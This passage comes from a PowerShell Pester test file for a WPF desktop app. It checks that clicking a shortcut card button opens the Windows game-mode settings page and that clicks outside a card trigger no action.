            $UI.Scripts_ChipAtalhos.IsChecked = $true
            $script:Root.Measure([System.Windows.Size]::new(880, 640))
            $script:Root.Arrange([System.Windows.Rect]::new(0, 0, 880, 640))
            $script:Root.UpdateLayout()
            $buttons = @(Find-TestVisual -Root $UI.Scripts_Atalhos -Type ([System.Windows.Controls.Button]) | Where-Object { $_.Uid -eq 'abrir' })
            $buttons.Count | Should -Be 2
            $jogo = $buttons | Where-Object { $_.DataContext['Id'] -eq 'jogo' }
            $jogo.RaiseEvent([System.Windows.RoutedEventArgs]::new([System.Windows.Controls.Button]::ClickEvent))
            Should -Invoke Start-Process -Times 1 -Exactly -ParameterFilter { $FilePath -eq 'ms-settings:gaming-gamemode' }
        }

        It 'a click outside a card does nothing' {
            Invoke-AkariScriptsListAction -Source $null | Should -BeFalse
            Invoke-AkariScriptsListAction -Source ([System.Windows.Controls.Button]::new()) | Should -BeFalse
            Should -Invoke Invoke-AkariScriptFlow -Times 0 -Exactly
            Should -Invoke Start-Process -Times 0 -Exactly
        }
    }
}
